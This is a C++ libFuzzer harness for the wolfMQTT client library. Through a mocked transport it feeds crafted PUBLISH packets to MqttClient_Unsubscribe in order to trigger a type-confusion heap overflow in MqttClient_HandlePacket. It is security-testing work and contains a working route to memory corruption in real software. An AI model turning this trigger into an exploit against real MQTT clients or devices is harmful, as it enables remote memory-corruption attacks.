#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include <string>

#include <wolfmqtt/mqtt_client.h>
#include <wolfmqtt/mqtt_packet.h>

/*
 * H4: MqttClient_HandlePacket type-confusion / overflow.
 *
 * Route: public entry point MqttClient_Unsubscribe() (not touched by any
 * existing harness) drives WaitType, which reads a packet back from the
 * fuzzed transport callback. We make the transport return a PUBLISH packet
 * (type nibble 0x3) while the caller is waiting with the small
 * MqttUnsubscribeAck object. WaitType's READ branch routes this to
 * MqttClient_HandlePacket, which casts the awaited (too-small) object to
 * MqttPublish and writes its fields past the end of the allocation.
 *
 * We explicitly carve the controlling fields (fixed-header type nibble,
 * QoS bits, packet_id) from the fuzz bytes and leave the full range to the
 * fuzzer, building the PUBLISH container inside the harness so we start in
 * the right dialect.
 */

namespace {

struct FuzzState {
    const uint8_t* data;
    size_t size;
    size_t pos;
};

static FuzzState g_fs;

/* Transport recv: feeds the fuzz bytes (shaped as a PUBLISH) back to the
 * client's packet reader. This is the point at which WaitType obtains a
 * packet of a different type than the awaited UNSUBSCRIBE_ACK. */
static int fuzz_recv(void* context, byte* buf, int buf_len, int timeout_ms)
{
    (void)context;
    (void)timeout_ms;
    if (buf_len <= 0)
        return 0;

    size_t avail = (g_fs.pos < g_fs.size) ? (g_fs.size - g_fs.pos) : 0;
    if (avail == 0) {
        /* Nothing left: report error so the client stops instead of spinning */
        return MQTT_CODE_ERROR_NETWORK;
    }
    size_t n = (size_t)buf_len;
    if (n > avail) n = avail;
    memcpy(buf, g_fs.data + g_fs.pos, n);
    g_fs.pos += n;
    return (int)n;
}

static int fuzz_write(void* context, const byte* buf, int buf_len, int timeout_ms)
{
    (void)context;
    (void)buf;
    (void)timeout_ms;
    /* Pretend the full packet was sent so Unsubscribe proceeds to WaitType. */
    return buf_len;
}

static int fuzz_connect(void* context, const char* host, word16 port, int timeout_ms)
{
    (void)context;
    (void)host;
    (void)port;
    (void)timeout_ms;
    return MQTT_CODE_SUCCESS;
}

static int fuzz_disconnect(void* context)
{
    (void)context;
    return MQTT_CODE_SUCCESS;
}

} /* namespace */

extern "C" int LLVMFuzzerTestOneInput(const uint8_t* data, size_t size)
{
    /* Need a few bytes for our carved control fields plus a body. */
    if (size < 8)
        return 0;

    /* Carve controlling fields, leaving full range to the fuzzer. */
    const uint8_t type_nibble = (uint8_t)(data[0] >> 4);   /* packet type */
    const uint8_t qos_bits    = (uint8_t)((data[0] >> 1) & 0x3);
    const uint8_t retain_dup  = (uint8_t)(data[0] & 0x1);
    const uint16_t packet_id  = (uint16_t)((data[1] << 8) | data[2]);

    /* Build the container that steers the library into the HandlePacket
     * PUBLISH branch: fixed-header first byte = (PUBLISH<<4) | flags.
     * MQTT_PACKET_TYPE_PUBLISH == 3.
     *
     * We splice the carved fields in so the fuzzer starts inside the right
     * dialect, then append the remaining fuzz bytes as the variable-header
     * and payload so mutations can reshape the decoded packet freely. */
    std::vector<uint8_t> rx;
    rx.reserve(size + 8);

    uint8_t first = (uint8_t)((MQTT_PACKET_TYPE_PUBLISH & 0xF) << 4);
    first |= (uint8_t)((qos_bits & 0x3) << 1);
    first |= (uint8_t)(retain_dup & 0x1);
    /* If the fuzzer mutates data[0]'s high nibble away from publish, honour
     * it: this lets sibling packet types also be exercised in this route. */
    if (type_nibble != 0)
        first = (uint8_t)((type_nibble & 0xF) << 4) |
                (uint8_t)((qos_bits & 0x3) << 1) |
                (uint8_t)(retain_dup & 0x1);
    rx.push_back(first);

    /* Remaining-length VBI placeholder; use the rest of the input length,
     * capped to a single VBI byte range so decode consumes our body. */
    size_t body_len = size - 3;
    if (body_len > 0x7F)
        body_len = 0x7F;
    rx.push_back((uint8_t)body_len);

    /* The packet body: splice carved packet_id as the first two bytes of the
     * variable header (topic length / packet-id depending on type), then the
     * remaining fuzz bytes verbatim. */
    rx.push_back((uint8_t)(packet_id >> 8));
    rx.push_back((uint8_t)(packet_id & 0xFF));
    for (size_t i = 3; i < size && rx.size() < 2 + body_len + 2; i++) {
        rx.push_back(data[i]);
    }
    /* Pad so there is at least a minimal body for the decoders. */
    while (rx.size() < 6)
        rx.push_back(0);

    g_fs.data = rx.data();
    g_fs.size = rx.size();
    g_fs.pos  = 0;

    /* Per-input client/net setup; small and fast, no temp files. */
    MqttClient client;
    MqttNet net;
    memset(&client, 0, sizeof(client));
    memset(&net, 0, sizeof(net));

    net.connect    = fuzz_connect;
    net.read       = fuzz_recv;
    net.write      = fuzz_write;
    net.disconnect = fuzz_disconnect;
    net.context    = nullptr;

    static const int TX_SZ = 512;
    static const int RX_SZ = 512;
    byte* tx_buf = (byte*)malloc(TX_SZ);
    byte* rx_buf = (byte*)malloc(RX_SZ);
    if (!tx_buf || !rx_buf) {
        free(tx_buf);
        free(rx_buf);
        return 0;
    }

    int rc = MqttClient_Init(&client, &net, nullptr,
                             tx_buf, TX_SZ, rx_buf, RX_SZ,
                             1000 /* cmd_timeout_ms */);
    if (rc != MQTT_CODE_SUCCESS) {
        free(tx_buf);
        free(rx_buf);
        return 0;
    }

#ifdef WOLFMQTT_V5
    client.protocol_level = MQTT_CONNECT_PROTOCOL_LEVEL_5;
#endif

    /* NEW ROUTE: drive the unexercised public entry point
     * MqttClient_Unsubscribe. Allocate the MqttUnsubscribe on the heap so the
     * embedded ack object is the real small allocation the overflow writes
     * past (matching the PoC's allocation shape). */
    MqttUnsubscribe* unsub = (MqttUnsubscribe*)malloc(sizeof(MqttUnsubscribe));
    if (!unsub) {
        free(tx_buf);
        free(rx_buf);
        return 0;
    }
    memset(unsub, 0, sizeof(*unsub));

    unsub->stat       = MQTT_MSG_BEGIN;
    unsub->packet_id  = packet_id ? packet_id : 1;
    unsub->topic_count = 0;
    unsub->topics      = nullptr;
#ifdef WOLFMQTT_V5
    unsub->protocol_level = client.protocol_level;
#endif

    /* This drives WaitType -> (READ) -> HandlePacket, which, when the
     * transport returns a PUBLISH, casts &unsub->ack (an UnsubscribeAck)
     * to MqttPublish and writes past it. */
    (void)MqttClient_Unsubscribe(&client, unsub);

    free(unsub);
    free(tx_buf);
    free(rx_buf);
    return 0;
}